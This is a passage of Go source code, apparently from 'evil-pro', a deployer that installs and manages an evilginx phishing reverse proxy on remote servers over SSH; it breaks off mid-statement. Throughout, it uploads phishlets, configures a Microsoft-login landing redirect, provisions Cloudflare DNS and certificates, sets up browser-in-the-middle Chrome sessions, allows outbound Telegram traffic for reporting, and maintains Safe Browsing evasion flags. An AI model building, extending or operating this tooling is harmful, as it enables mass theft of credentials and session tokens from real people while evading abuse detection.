package main

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"sort"
	"strings"
	"sync"
	"time"
)

// ---------------------------------------------------------------------------
// jobs
// ---------------------------------------------------------------------------

type Job struct {
	ID        string            `json:"id"`
	ProfileID string            `json:"profile_id"`
	Kind      string            `json:"kind"`
	Status    string            `json:"status"` // running | done | error
	Lines     []string          `json:"lines"`
	Err       string            `json:"err"`
	Result    map[string]string `json:"result,omitempty"`
	Started   int64             `json:"started"`
	Finished  int64             `json:"finished"`

	mu sync.Mutex
}

func (j *Job) log(line string) {
	j.mu.Lock()
	defer j.mu.Unlock()
	ts := time.Now().Format("15:04:05")
	j.Lines = append(j.Lines, ts+"  "+line)
	if len(j.Lines) > 3000 {
		j.Lines = j.Lines[len(j.Lines)-3000:]
	}
}

func (j *Job) logf(f string, a ...interface{}) { j.log(fmt.Sprintf(f, a...)) }

func (j *Job) done(err error) {
	j.mu.Lock()
	if err != nil {
		j.Status = "error"
		j.Err = err.Error()
	} else {
		j.Status = "done"
	}
	j.Finished = time.Now().Unix()
	j.mu.Unlock()
}

func (j *Job) snack() (string, string, []string, map[string]string) {
	j.mu.Lock()
	defer j.mu.Unlock()
	return j.Status, j.Err, append([]string(nil), j.Lines...), j.Result
}

// ---------------------------------------------------------------------------
// install options
// ---------------------------------------------------------------------------

type InstallOpts struct {
	Fresh    bool   `json:"fresh"`     // overwrite config.json / lures
	WithCF   bool   `json:"with_cf"`   // create DNS records via Cloudflare
	WithCert bool   `json:"with_cert"` // issue a wildcard cert via DNS-01 (legacy)
	CertMode string `json:"cert_mode"` // "autocert" | "wildcard" (empty = legacy WithCert)
	BitM     bool   `json:"bitm"`      // install Chrome + Xvfb + openbox units
	Telegram bool   `json:"telegram"`  // write telegram creds into config
	Harden   bool   `json:"harden"`    // firewall, free port 53, sysctl/sshd/swap
}

// wantsWildcard reports whether the install should issue a wildcard cert via
// Cloudflare DNS-01 rather than relying on per-host autocert.
func (o InstallOpts) wantsWildcard() bool {
	if o.CertMode != "" {
		return o.CertMode == "wildcard"
	}
	return o.WithCert
}

// sha256Hex returns the lowercase hex digest of data.
func sha256Hex(data []byte) string {
	sum := sha256.Sum256(data)
	return hex.EncodeToString(sum[:])
}

func fileSHA256(path string) (string, error) {
	b, err := os.ReadFile(path)
	if err != nil {
		return "", err
	}
	return sha256Hex(b), nil
}

// bitmDepsSystemdUnits are the two small units a BitM box needs besides Chrome:
// a virtual display and a window manager so popups can take focus (without a
// WM, headful Chrome never gets transient activation and window.open is blocked).
const xvfbUnit = `[Unit]
Description=Virtual X display for browser sessions
[Service]
ExecStart=/usr/bin/Xvfb :99 -screen 0 1920x1080x24 -nolisten tcp
Restart=always
[Install]
WantedBy=multi-user.target
`

const bitmWMUnit = `[Unit]
Description=Window manager for the BitM virtual display (:99)
After=xvfb.service
Requires=xvfb.service

[Service]
Environment=DISPLAY=:99
ExecStart=/usr/bin/openbox --sm-disable
Restart=always
RestartSec=2

[Install]
WantedBy=multi-user.target
`

// setupBitmDeps installs Chrome, Xvfb and openbox and enables the display units.
// The engine automatically uses DISPLAY=:99 when /tmp/.X11-unix/X99 exists
// (unless BITM_HEADLESS is set), so no service env override is needed.
func (a *App) setupBitmDeps(j *Job, c *SSH, arch string) error {
	j.log("── bitm browser dependencies")
	if _, err := jrun(j, c, "DEBIAN_FRONTEND=noninteractive apt-get install -y xvfb openbox"); err != nil {
		j.logf("warning: xvfb/openbox install failed: %v", err)
	}
	chromeOK, _ := c.Run("command -v google-chrome-stable >/dev/null 2>&1 && echo yes")
	if strings.TrimSpace(chromeOK) != "yes" {
		deb := "/tmp/google-chrome-stable_current_amd64.deb"
		if strings.Contains(arch, "aarch64") || strings.Contains(arch, "arm64") {
			deb = "/tmp/google-chrome-stable_current_arm64.deb"
		}
		cmd := fmt.Sprintf("wget -q -O %s https://dl.google.com/linux/direct/google-chrome-stable_current_%s.deb && DEBIAN_FRONTEND=noninteractive apt-get install -y %s",
			shq(deb), map[bool]string{true: "arm64", false: "amd64"}[strings.Contains(arch, "aarch64") || strings.Contains(arch, "arm64")], shq(deb))
		if _, err := jrun(j, c, cmd); err != nil {
			j.logf("warning: Chrome install failed: %v", err)
		} else {
			jrun(j, c, "rm -f "+shq(deb))
		}
	}
	if err := c.Upload([]byte(xvfbUnit), "/etc/systemd/system/xvfb.service", 0o644); err != nil {
		return err
	}
	if err := c.Upload([]byte(bitmWMUnit), "/etc/systemd/system/bitm-wm.service", 0o644); err != nil {
		return err
	}
	jrun(j, c, "systemctl daemon-reload")
	jrun(j, c, "systemctl enable --now xvfb")
	jrun(j, c, "systemctl enable --now bitm-wm")
	if out, _ := c.Run("command -v google-chrome-stable || command -v chromium || true"); strings.TrimSpace(out) != "" {
		j.logf("chrome: %s", strings.TrimSpace(out))
	}
	return nil
}

// applyHardening applies the host hardening set in one idempotent pass: sysctl
// limits, sshd connection limits, a 2 GB swapfile when none exists, and ufw.
// secureDashboard binds/closes the plaintext dashboard port; cfProxy restricts
// public 80/443 to Cloudflare's published ranges.
func (a *App) applyHardening(j *Job, c *SSH, isApt bool, secureDashboard bool, cfProxy bool) {
	j.log("── hardening (sysctl, sshd, swap, firewall)")
	sysctl := "fs.file-max = 500000\nnet.core.somaxconn = 8192\nnet.ipv4.tcp_fin_timeout = 15\nnet.ipv4.tcp_max_syn_backlog = 8192\nvm.swappiness = 10\n"
	if err := c.Upload([]byte(sysctl), "/etc/sysctl.d/99-evilpro.conf", 0o644); err == nil {
		jrun(j, c, "sysctl --system >/dev/null 2>&1 || true")
	}
	sshd := "MaxStartups 30:50:200\nPerSourceMaxStartups 12\n"
	if err := c.Upload([]byte(sshd), "/etc/ssh/sshd_config.d/99-evilpro.conf", 0o644); err == nil {
		jrun(j, c, "systemctl reload ssh 2>/dev/null || systemctl reload sshd 2>/dev/null || true")
	}
	// swapfile: only create when nothing is swapped and there is room on disk
	swapCmd := "if [ -z \"$(swapon --show --noheadings 2>/dev/null)\" ] && [ ! -f /swapfile ]; then fallocate -l 2G /swapfile 2>/dev/null || dd if=/dev/zero of=/swapfile bs=1M count=2048 status=none; chmod 600 /swapfile; mkswap /swapfile >/dev/null; swapon /swapfile; grep -q '^/swapfile ' /etc/fstab || echo '/swapfile none swap sw 0 0' >> /etc/fstab; fi"
	if out, err := jrun(j, c, swapCmd); err != nil {
		j.logf("warning: swap setup failed: %v", out)
	}
	if isApt {
		for _, r := range []string{"22/tcp", "53/udp", "80/tcp", "443/tcp"} {
			jrun(j, c, "ufw allow "+r)
		}
		if secureDashboard {
			jrun(j, c, "ufw --force delete allow 5000/tcp >/dev/null 2>&1 || true")
		} else {
			jrun(j, c, "ufw allow 5000/tcp")
		}
		jrun(j, c, "ufw allow out to 149.154.160.0/20")
		jrun(j, c, "ufw allow out to 91.108.4.0/22")
		jrun(j, c, "ufw allow out to 91.108.56.0/22")
		if cfProxy {
			if !a.lockUFWToCloudflare(j, c) {
				j.log("warning: could not apply Cloudflare-only firewall; keeping 80/443 open")
			}
		}
		jrun(j, c, "ufw --force enable")
	}
}

// lockUFWToCloudflare replaces open 80/443 rules with Cloudflare's published
// IPv4/IPv6 ranges. Returns false without touching the rules if the lists
// cannot be fetched or parsed.
func (a *App) lockUFWToCloudflare(j *Job, c *SSH) bool {
	out4, err4 := c.Run("curl -fsSL --max-time 20 https://www.cloudflare.com/ips-v4")
	out6, err6 := c.Run("curl -fsSL --max-time 20 https://www.cloudflare.com/ips-v6")
	if err4 != nil || err6 != nil {
		return false
	}
	var cidrs []string
	for _, raw := range strings.Split(out4+"\n"+out6, "\n") {
		s := strings.TrimSpace(raw)
		if s == "" {
			continue
		}
		if _, _, err := net.ParseCIDR(s); err != nil {
			return false
		}
		cidrs = append(cidrs, s)
	}
	if len(cidrs) == 0 {
		return false
	}
	for _, cidr := range cidrs {
		c.Run(fmt.Sprintf("ufw allow from %s to any port 80 proto tcp", cidr))
		c.Run(fmt.Sprintf("ufw allow from %s to any port 443 proto tcp", cidr))
	}
	c.Run("ufw --force delete allow 80/tcp")
	c.Run("ufw --force delete allow 443/tcp")
	j.logf("firewall: 80/443 restricted to %d Cloudflare ranges", len(cidrs))
	return true
}

// ---------------------------------------------------------------------------
// helpers
// ---------------------------------------------------------------------------

func tailLines(s string, n int) []string {
	s = strings.ReplaceAll(s, "\r\n", "\n")
	parts := strings.Split(strings.TrimRight(s, "\n"), "\n")
	if len(parts) > n {
		parts = parts[len(parts)-n:]
	}
	return parts
}

// fixResolverCmd makes /etc/resolv.conf a REAL file with public resolvers.
// Writing *through* the systemd stub symlink only fills /run (tmpfs), so the
// setting is lost on the next reboot: the symlink dangles, DNS dies and the
// engine can no longer resolve the provider ("lookup login.microsoftonline.com
// on [::1]:53: server misbehaving"). Public resolvers are used because the
// engine itself binds :53.
const fixResolverCmd = "chattr -i /etc/resolv.conf 2>/dev/null; if [ -L /etc/resolv.conf ]; then rm -f /etc/resolv.conf; fi; printf 'nameserver 1.1.1.1\\nnameserver 8.8.8.8\\nnameserver 1.0.0.1\\noptions timeout:2 attempts:2\\n' > /etc/resolv.conf; chmod 644 /etc/resolv.conf; true"

func fileExists(p string) bool {
	st, err := os.Stat(p)
	return err == nil && !st.IsDir()
}

// looksLikeRepo reports whether dir is an evil-pro repo or portable root.
func looksLikeRepo(dir string) bool {
	if strings.TrimSpace(dir) == "" {
		return false
	}
	if fileExists(filepath.Join(dir, "extension", "manifest.json")) {
		return true
	}
	return fileExists(filepath.Join(dir, "go.mod"))
}

// resolveRepo returns want when it is a real repo/portable root, else searches
// the binary's own folder, its parent, and the working directory (and parent).
// This is what makes a mistyped -repo, a path split on spaces, or a moved folder
// self-correct instead of silently pointing one directory too high.
func resolveRepo(want string) string {
	if looksLikeRepo(want) {
		return want
	}
	root := appRoot()
	wd, _ := os.Getwd()
	for _, c := range []string{root, filepath.Dir(root), wd, filepath.Dir(wd)} {
		if looksLikeRepo(c) {
			return c
		}
	}
	return want
}

// buildEnv gives the local `go build` a cache/temp inside the app folder, so it
// works even when the process has no write access to the user profile.
func buildEnv() []string {
	root := appRoot()
	cache := filepath.Join(root, ".gocache")
	tmp := filepath.Join(root, ".gotmp")
	_ = os.MkdirAll(cache, 0o755)
	_ = os.MkdirAll(tmp, 0o755)
	env := append([]string{}, os.Environ()...)
	env = append(env, "GOCACHE="+cache, "GOTMPDIR="+tmp, "GOFLAGS=")
	return env
}

// binaryCandidates lists the places a prebuilt engine binary may live, in order.
func (a *App) binaryCandidates(goarch string) []string {
	set := a.store.Settings()
	name := "evilginx-linux"
	if goarch == "arm64" {
		name = "evilginx-linux-arm64"
	}
	var cands []string
	if goarch == "arm64" && set.BinArm64 != "" {
		cands = append(cands, set.BinArm64)
	}
	if goarch == "amd64" && set.BinAmd64 != "" {
		cands = append(cands, set.BinAmd64)
	}
	cands = append(cands,
		filepath.Join(set.RepoDir, "build", name),
		filepath.Join(appRoot(), name),
		filepath.Join(set.RepoDir, name),
	)
	return cands
}

func (a *App) resolveBinary(arch string) (string, error) {
	set := a.store.Settings()
	var goarch string
	switch arch {
	case "x86_64", "amd64":
		goarch = "amd64"
	case "aarch64", "arm64":
		goarch = "arm64"
	default:
		return "", fmt.Errorf("unsupported remote architecture: %s", arch)
	}

	for _, c := range a.binaryCandidates(goarch) {
		if fileExists(c) {
			return c, nil
		}
	}
	if !set.AutoBuild {
		return "", fmt.Errorf("no %s binary found (looked in %v) and auto-build is off", goarch, a.binaryCandidates(goarch))
	}
	if _, err := exec.LookPath("go"); err != nil {
		return "", fmt.Errorf("no %s binary bundled and 'go' is not installed locally", goarch)
	}

	out := filepath.Join(appRoot(), "evilginx-linux")
	if goarch == "arm64" {
		out = filepath.Join(appRoot(), "evilginx-linux-arm64")
	}
	if set.RepoDir != "" && fileExists(filepath.Join(set.RepoDir, "go.mod")) {
		out = filepath.Join(set.RepoDir, "build", "evilginx-linux")
		if goarch == "arm64" {
			out = filepath.Join(set.RepoDir, "build", "evilginx-linux-arm64")
		}
	}
	_ = os.MkdirAll(filepath.Dir(out), 0o755)

	cmd := exec.Command("go", "build", "-mod=vendor", "-o", out, ".")
	cmd.Dir = set.RepoDir
	cmd.Env = append(buildEnv(), "GOOS=linux", "GOARCH="+goarch, "CGO_ENABLED=0")
	o, err := cmd.CombinedOutput()
	if err != nil {
		_ = os.Remove(out)
		return "", fmt.Errorf("go build (%s) failed: %v\n%s", goarch, err, string(o))
	}
	return out, nil
}

func (a *App) selectedPhishletBitm(p *Profile) bool {
	if p == nil {
		return false
	}
	for _, m := range a.localPhishletsMeta() {
		if name, _ := m["name"].(string); strings.EqualFold(name, p.Phishlet) {
			b, _ := m["bitm"].(bool)
			return b
		}
	}
	return false
}
func (a *App) phishletFiles(p *Profile) (map[string][]byte, error) {
	dir := filepath.Join(a.store.Settings().RepoDir, "phishlets")
	out := map[string][]byte{}
	entries, err := os.ReadDir(dir)
	if err == nil {
		for _, e := range entries {
			if e.IsDir() || !strings.HasSuffix(e.Name(), ".yaml") {
				continue
			}
			b, err := os.ReadFile(filepath.Join(dir, e.Name()))
			if err == nil {
				out[e.Name()] = b
			}
		}
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("no phishlet YAML found in %s", dir)
	}
	return out, nil
}

func jsonBytes(v interface{}) []byte {
	b, _ := json.MarshalIndent(v, "", "  ")
	return b
}

// ---------------------------------------------------------------------------
// install / update
// ---------------------------------------------------------------------------

func (a *App) newJob(profileID, kind string) *Job {
	j := &Job{ID: newID(), ProfileID: profileID, Kind: kind, Status: "running", Started: time.Now().Unix()}
	a.jobs.put(j)
	return j
}

func (a *App) StartInstall(p *Profile, opts InstallOpts) *Job {
	j := a.newJob(p.ID, "install")
	go func() {
		defer func() {
			if r := recover(); r != nil {
				j.done(fmt.Errorf("panic: %v", r))
			}
		}()
		j.done(a.runInstall(j, p, opts))
	}()
	return j
}

func (a *App) StartUpdate(p *Profile) *Job {
	j := a.newJob(p.ID, "update")
	go func() { j.done(a.runUpdate(j, p)) }()
	return j
}

func (a *App) StartAction(p *Profile, action string) *Job {
	j := a.newJob(p.ID, action)
	go func() { j.done(a.runAction(j, p, action)) }()
	return j
}

func (a *App) StartUninstall(p *Profile) *Job {
	j := a.newJob(p.ID, "uninstall")
	go func() { j.done(a.runUninstall(j, p)) }()
	return j
}

func (a *App) StartRepair(p *Profile) *Job {
	j := a.newJob(p.ID, "repair")
	go func() { j.done(a.runRepair(j, p)) }()
	return j
}

// StartSyncPhishlets uploads every local phishlet YAML to the server and asks
// the engine to reload its phishlets directory (no restart needed when the
// engine API is reachable).
func (a *App) StartSyncPhishlets(p *Profile) *Job {
	j := a.newJob(p.ID, "phishlets-sync")
	go func() {
		defer func() {
			if r := recover(); r != nil {
				j.done(fmt.Errorf("panic: %v", r))
			}
		}()
		j.done(a.runSyncPhishlets(j, p, "", nil))
	}()
	return j
}

// StartUploadPhishlet writes one phishlet YAML to the server (and keeps a local
// copy so later deploys carry it) then reloads the engine's phishlets.
func (a *App) StartUploadPhishlet(p *Profile, name string, data []byte) *Job {
	j := a.newJob(p.ID, "phishlet-upload")
	go func() {
		defer func() {
			if r := recover(); r != nil {
				j.done(fmt.Errorf("panic: %v", r))
			}
		}()
		j.done(a.runSyncPhishlets(j, p, name, data))
	}()
	return j
}

// uploadLocalPhishlets pushes every phishlet YAML from the local repo to the
// server's phishlets directory.
func (a *App) uploadLocalPhishlets(j *Job, c *SSH, p *Profile, dir string) (int, error) {
	pls, err := a.phishletFiles(p)
	if err != nil {
		return 0, err
	}
	names := make([]string, 0, len(pls))
	for name := range pls {
		names = append(names, name)
	}
	sort.Strings(names)
	for _, name := range names {
		if err := c.Upload(pls[name], dir+"/phishlets/"+name, 0o644); err != nil {
			return 0, err
		}
		j.logf("  uploaded phishlets/%s (%d bytes)", name, len(pls[name]))
	}
	return len(names), nil
}

// refreshEnginePhishlets asks the running engine to re-read its phishlets
// directory. It returns the names the engine added and refreshed so the caller
// can tell whether an upload actually parsed.
func (a *App) refreshEnginePhishlets(j *Job, p *Profile) ([]string, []string, error) {
	var out struct {
		Added     []string `json:"added"`
		Refreshed []string `json:"refreshed"`
	}
	code, err := a.engineCall(p, "POST", "phishlets/refresh", nil, &out)
	if err != nil {
		return nil, nil, fmt.Errorf("engine refresh: %v", err)
	}
	if code != 200 {
		return nil, nil, fmt.Errorf("engine refresh returned HTTP %d", code)
	}
	j.logf("engine refresh: added=%v refreshed=%v", out.Added, out.Refreshed)
	return out.Added, out.Refreshed, nil
}

func (a *App) runSyncPhishlets(j *Job, p *Profile, uploadName string, uploadData []byte) error {
	c, err := dial(p, func(fp string) { a.pinHostKey(p.ID, fp) })
	if err != nil {
		return fmt.Errorf("%s", classifySSH(err))
	}
	defer c.Close()
	dir := orDefault(p.InstallDir, "/root/evilginx2")
	j.logf("phishlets directory: %s/phishlets", dir)
	if _, err := jrun(j, c, "mkdir -p "+shq(dir+"/phishlets")); err != nil {
		return err
	}
	checkName := ""
	if uploadName != "" {
		if err := c.Upload(uploadData, dir+"/phishlets/"+uploadName, 0o644); err != nil {
			return err
		}
		j.logf("  uploaded phishlets/%s (%d bytes)", uploadName, len(uploadData))
		checkName = strings.TrimSuffix(uploadName, filepath.Ext(uploadName))
		// keep a local copy so future installs and syncs include it
		if set := a.store.Settings(); set.RepoDir != "" {
			pdir := filepath.Join(set.RepoDir, "phishlets")
			if err := os.MkdirAll(pdir, 0o755); err == nil {
				if err := os.WriteFile(filepath.Join(pdir, uploadName), uploadData, 0o644); err == nil {
					j.logf("  saved local copy %s", filepath.Join(pdir, uploadName))
				} else {
					j.logf("warning: could not save local copy: %v", err)
				}
			}
		}
	} else {
		n, err := a.uploadLocalPhishlets(j, c, p, dir)
		if err != nil {
			return err
		}
		j.logf("uploaded %d phishlet file(s)", n)
	}
	added, refreshed, err := a.refreshEnginePhishlets(j, p)
	if err != nil {
		j.logf("warning: %v - restarting engine to pick up phishlets", err)
		if _, rerr := jrun(j, c, "systemctl restart evilginx"); rerr != nil {
			return rerr
		}
		time.Sleep(1500 * time.Millisecond)
		st, _ := c.Run("systemctl is-active evilginx")
		if strings.TrimSpace(st) != "active" {
			return fmt.Errorf("evilginx is %s after restart", strings.TrimSpace(st))
		}
		j.logf("evilginx restarted (%s)", strings.TrimSpace(st))
		return nil
	}
	if checkName != "" {
		ok := false
		for _, n := range append(append([]string{}, added...), refreshed...) {
			if strings.EqualFold(n, checkName) {
				ok = true
				break
			}
		}
		if !ok {
			return fmt.Errorf("phishlet %q did not load - check the YAML (journalctl -u evilginx)", checkName)
		}
	}
	return nil
}

// runRepair re-applies the essential config (phishlet bound + enabled, anti-GSB
// flags) and restarts — used to recover an existing deployment whose config was
// altered, without touching user data.
func (a *App) runRepair(j *Job, p *Profile) error {
	j.logf("repairing config on %s", p.Host)
	c, err := dial(p, func(fp string) { a.pinHostKey(p.ID, fp) })
	if err != nil {
		return fmt.Errorf("%s", classifySSH(err))
	}
	defer c.Close()
	a.ensureConfig(j, c, p)
	a.syncCredsFromServer(p)
	jrun(j, c, fixResolverCmd)
	if _, err := jrun(j, c, "systemctl restart evilginx"); err != nil {
		return err
	}
	return a.verify(j, c, p, orDefault(p.InstallDir, "/root/evilginx2"))
}

// jrun logs and runs a command, returning an error on non-zero exit.
func jrun(j *Job, c *SSH, cmd string) (string, error) {
	j.log("$ " + cmd)
	out, err := c.Run(cmd)
	if t := strings.TrimSpace(out); t != "" {
		for _, l := range tailLines(t, 5) {
			j.log("  " + l)
		}
	}
	if err != nil {
		return out, fmt.Errorf("%s", strings.TrimSpace(out))
	}
	return out, nil
}

func (a *App) runInstall(j *Job, p *Profile, opts InstallOpts) error {
	dir := p.InstallDir
	if p.Domain == "" {
		return fmt.Errorf("profile has no domain set")
	}
	j.logf("installing evil-pro on %s@%s (%s)", p.User, p.Host, dir)

	// connect + preflight -----------------------------------------------------
	j.log("── connect")
	c, err := dial(p, func(fp string) { a.pinHostKey(p.ID, fp) })
	if err != nil {
		return err
	}
	defer c.Close()
	pr, err := c.Probe()
	if err != nil {
		return err
	}
	j.logf("host: %s | kernel: %s | arch: %s", pr.OS, pr.Kernel, pr.Arch)
	if pr.UID != "0" {
		j.logf("note: user '%s' is not root — using sudo", pr.User)
	}
	if pr.MemoryMB > 0 && pr.MemoryMB < 900 {
		j.logf("warning: only %d MB RAM detected — 1 GB+ recommended", pr.MemoryMB)
	}
	isApt := strings.Contains(strings.ToLower(pr.OS), "ubuntu") || strings.Contains(strings.ToLower(pr.OS), "debian")
	if !isApt {
		j.logf("warning: %s is not Debian/Ubuntu — package steps may differ", pr.OS)
	}

	// packages ----------------------------------------------------------------
	j.log("── packages")
	wildcard := opts.wantsWildcard()
	if isApt {
		if _, err := jrun(j, c, "DEBIAN_FRONTEND=noninteractive apt-get update -y"); err != nil {
			return err
		}
		pkgs := "curl wget ca-certificates dnsutils ufw"
		if wildcard {
			pkgs += " certbot python3-certbot-dns-cloudflare"
		}
		if _, err := jrun(j, c, "DEBIAN_FRONTEND=noninteractive apt-get install -y "+pkgs); err != nil {
			return err
		}
	} else {
		if _, err := jrun(j, c, "dnf install -y curl ca-certificates bind-utils firewalld"); err != nil {
			return err
		}
	}
	if opts.BitM || a.selectedPhishletBitm(p) {
		if err := a.setupBitmDeps(j, c, pr.Arch); err != nil {
			return err
		}
	}

	// free port 53 ------------------------------------------------------------
	if opts.Harden {
		j.log("── free port 53")
		if _, err := jrun(j, c, "systemctl stop systemd-resolved 2>/dev/null; systemctl disable systemd-resolved 2>/dev/null; true"); err != nil {
			return err
		}
		jrun(j, c, fixResolverCmd)
	}

	// directories -------------------------------------------------------------
	j.log("── directories")
	if _, err := jrun(j, c, fmt.Sprintf("mkdir -p %s/{build,cfg/crt/wildcard,cfg/GeoIP,cfg/redirects,phishlets} && chmod 700 %s/cfg", shq(dir), shq(dir))); err != nil {
		return err
	}

	// public ip ---------------------------------------------------------------
	ip := a.publicIP(j, c)

	// binary ------------------------------------------------------------------
	j.log("── evilginx binary")
	binPath, err := a.resolveBinary(pr.Arch)
	if err != nil {
		return err
	}
	j.logf("local binary: %s", binPath)
	bin, err := os.ReadFile(binPath)
	if err != nil {
		return err
	}
	j.logf("uploading %.1f MB …", float64(len(bin))/1024/1024)
	if err := c.Upload(bin, dir+"/build/evilginx", 0o755); err != nil {
		return err
	}

	// phishlets ---------------------------------------------------------------
	j.log("── phishlets")
	pls, err := a.phishletFiles(p)
	if err != nil {
		return err
	}
	for name, data := range pls {
		if err := c.Upload(data, dir+"/phishlets/"+name, 0o644); err != nil {
			return err
		}
		j.logf("  %s", name)
	}
	if _, ok := pls[p.Phishlet+".yaml"]; !ok {
		return fmt.Errorf("phishlet %q not found in local phishlets dir", p.Phishlet)
	}

	// config ------------------------------------------------------------------
	cfgPath := dir + "/cfg/config.json"
	existing := false
	if _, err := c.Run("test -f " + shq(cfgPath)); err == nil {
		existing = true
	}
	if !existing || opts.Fresh {
		j.log("── config.json (fresh)")
		if err := c.Upload(a.buildConfig(p, opts, ip), cfgPath, 0o600); err != nil {
			return err
		}
	} else {
		j.log("── config.json (kept existing)")
	}
	a.ensureConfig(j, c, p)
	a.syncCredsFromServer(p)
	jrun(j, c, "touch "+shq(dir+"/cfg/blacklist.txt"))

	// landing redirect page ---------------------------------------------------
	if err := c.Upload([]byte(landingHTML), dir+"/cfg/redirects/landing.html", 0o644); err != nil {
		return err
	}
	cfg, _ := c.ReadFile(cfgPath)
	if !strings.Contains(string(cfg), "landing.html") {
		// add redirect entry directly into config.json
		var m map[string]interface{}
		if json.Unmarshal(cfg, &m) == nil {
			if _, ok := m["redirects"]; !ok {
				m["redirects"] = []map[string]interface{}{{
					"subdomain": "landing", "file": "landing.html",
					"target_url": "https://login.microsoftonline.com/", "turnstile": false,
				}}
				if err := c.Upload(jsonBytes(m), cfgPath, 0o600); err != nil {
					return err
				}
				j.log("  added landing.platoveriour-style redirect page")
			}
		}
	}

	// wildcard certificate (DNS-01 uses the Cloudflare API only) --------------
	wildcardOK := false
	if wildcard {
		if p.CFToken != "" {
			j.log("wildcard certificate (DNS-01)")
			if err := a.setupWildcardCert(j, c, p); err != nil {
				j.logf("warning: wildcard cert failed, falling back to autocert: %v", err)
			} else {
				wildcardOK = true
			}
		} else {
			j.log("warning: wildcard cert requested but no Cloudflare token - falling back to autocert")
		}
	}

	// dns + cloudflare edge ---------------------------------------------------
	cfProxied := false
	if opts.WithCF && p.CFToken != "" {
		j.log("cloudflare DNS")
		prox, err := a.setupCF(j, p, ip, wildcardOK)
		if err != nil {
			j.logf("warning: DNS step failed: %v", err)
		} else {
			cfProxied = prox
		}
	}

	// systemd -----------------------------------------------------------------
	j.log("systemd unit")
	if err := c.Upload([]byte(systemdUnit(p, wildcardOK)), "/etc/systemd/system/evilginx.service", 0o644); err != nil {
		return err
	}

	// hardening bundle (firewall, sysctl, sshd, swap) ------------------------
	if opts.Harden {
		a.applyHardening(j, c, isApt, wildcardOK, cfProxied)
	}

	// geoip -------------------------------------------------------------------
	// The engine reads -geoip-db <dir>/cfg/GeoIP (see systemdUnit), so the files
	// must land there, not in <dir>/GeoIP.
	j.log("── geoip databases")
	geo := dir + "/cfg/GeoIP"
	jrun(j, c, "mkdir -p "+shq(geo))
	jrun(j, c, fmt.Sprintf("curl -fsSL --max-time 120 -o %s/GeoLite2-City.mmdb https://github.com/P3TERX/GeoLite.mmdb/releases/latest/download/GeoLite2-City.mmdb || true", shq(geo)))
	jrun(j, c, fmt.Sprintf("curl -fsSL --max-time 120 -o %s/GeoLite2-ASN.mmdb https://github.com/P3TERX/GeoLite.mmdb/releases/latest/download/GeoLite2-ASN.mmdb || true", shq(geo)))
	if out, _ := c.Run(fmt.Sprintf("ls %s | wc -l", shq(geo))); out != "" {
		j.logf("  geodb files: %s", strings.TrimSpace(out))
	}

	// start -------------------------------------------------------------------
	j.log("── start service")
	if _, err := jrun(j, c, "systemctl daemon-reload"); err != nil {
		return err
	}
	if _, err := jrun(j, c, "systemctl enable evilginx"); err != nil {
		return err
	}
	if _, err := jrun(j, c, "systemctl restart evilginx"); err != nil {
		return err
	}

	if err := a.verify(j, c, p, dir); err != nil {
		return err
	}
	if p.ID != "" && p.Domain != "" {
		_, _, _, res := j.snack()
		code := ""
		if res != nil {
			code = res["dashboard_local_https"]
		}
		sub := strings.TrimSpace(p.DashboardSub)
		if sub == "" {
			sub = "panel"
		}
		panelURL := "https://" + sub + "." + p.Domain
		if code == "200" || code == "301" || code == "302" {
			a.store.Update(p.ID, func(pp *Profile) { pp.EngineURL = panelURL })
			j.logf("panel engine URL: %s", panelURL)
		} else if !wildcardOK {
			fallback := "http://" + p.Host + ":5000"
			a.store.Update(p.ID, func(pp *Profile) { pp.EngineURL = fallback })
			j.logf("panel engine URL (fallback): %s", fallback)
		}
	}
	return nil
}

// runUpdate pushes the local binary to a server with guards: upload to a
// staging path, verify the SHA-256 on the box, clear stale writers (ETXTBSY),
// keep a .bak copy, swap safely, health-check, and roll back if the service
// does not come back active.
func (a *App) runUpdate(j *Job, p *Profile) error {
	j.logf("updating binary on %s", p.Host)
	c, err := dial(p, func(fp string) { a.pinHostKey(p.ID, fp) })
	if err != nil {
		return err
	}
	defer c.Close()
	pr, err := c.Probe()
	if err != nil {
		return err
	}
	binPath, err := a.resolveBinary(pr.Arch)
	if err != nil {
		return err
	}
	bin, err := os.ReadFile(binPath)
	if err != nil {
		return err
	}
	localHash := sha256Hex(bin)
	dir := p.InstallDir
	live := dir + "/build/evilginx"
	staged := dir + "/build/evilginx.new"

	remoteHash := ""
	if out, err := c.Run("sha256sum " + shq(live) + " 2>/dev/null | awk '{print $1}'"); err == nil {
		remoteHash = strings.TrimSpace(out)
	}
	if remoteHash == localHash {
		j.logf("remote binary already matches local build (%s) - no upload needed", localHash[:12])
		if n, err := a.uploadLocalPhishlets(j, c, p, dir); err != nil {
			j.logf("warning: phishlet sync failed: %v", err)
		} else {
			j.logf("%d phishlet file(s) synced", n)
			if _, _, err := a.refreshEnginePhishlets(j, p); err != nil {
				j.logf("warning: %v", err)
			}
		}
		a.ensureConfig(j, c, p)
		if _, err := jrun(j, c, "systemctl is-active evilginx"); err != nil {
			return err
		}
		return a.verify(j, c, p, dir)
	}
	if remoteHash != "" {
		j.logf("remote %s → local %s", remoteHash[:12], localHash[:12])
	}

	j.logf("uploading %.1f MB → %s", float64(len(bin))/1024/1024, staged)
	if err := c.Upload(bin, staged, 0o755); err != nil {
		return err
	}
	got, _ := c.Run("sha256sum " + shq(staged) + " 2>/dev/null | awk '{print $1}'")
	if strings.TrimSpace(got) != localHash {
		return fmt.Errorf("upload hash mismatch: box has %q, expected %s", strings.TrimSpace(got), localHash)
	}
	j.logf("hash verified on box: %s", localHash[:12])
	// an aborted upload can leave an sftp-server holding the file open; the
	// service then loops on ETXTBSY (status=203/EXEC) after the swap
	jrun(j, c, "fuser "+shq(staged)+" 2>/dev/null | xargs -r kill -9 || true")

	// phishlets travel with the binary so a deploy/update is self-contained
	if n, err := a.uploadLocalPhishlets(j, c, p, dir); err != nil {
		j.logf("warning: phishlet sync failed: %v", err)
	} else {
		j.logf("%d phishlet file(s) synced", n)
	}

	// back up the running binary, stop the service, edit config while stopped
	jrun(j, c, fmt.Sprintf("cp -a %s %s 2>/dev/null || true", shq(live), shq(dir+"/build/evilginx.bak")))
	jrun(j, c, "systemctl stop evilginx || true")
	jrun(j, c, "pkill -9 -x chrome || true")
	a.ensureConfig(j, c, p)
	a.syncCredsFromServer(p)

	// swap: recreate the file instead of overwriting a busy inode
	swap := fmt.Sprintf("rm -f %s %s && cp %s %s && mv %s %s && chmod +x %s",
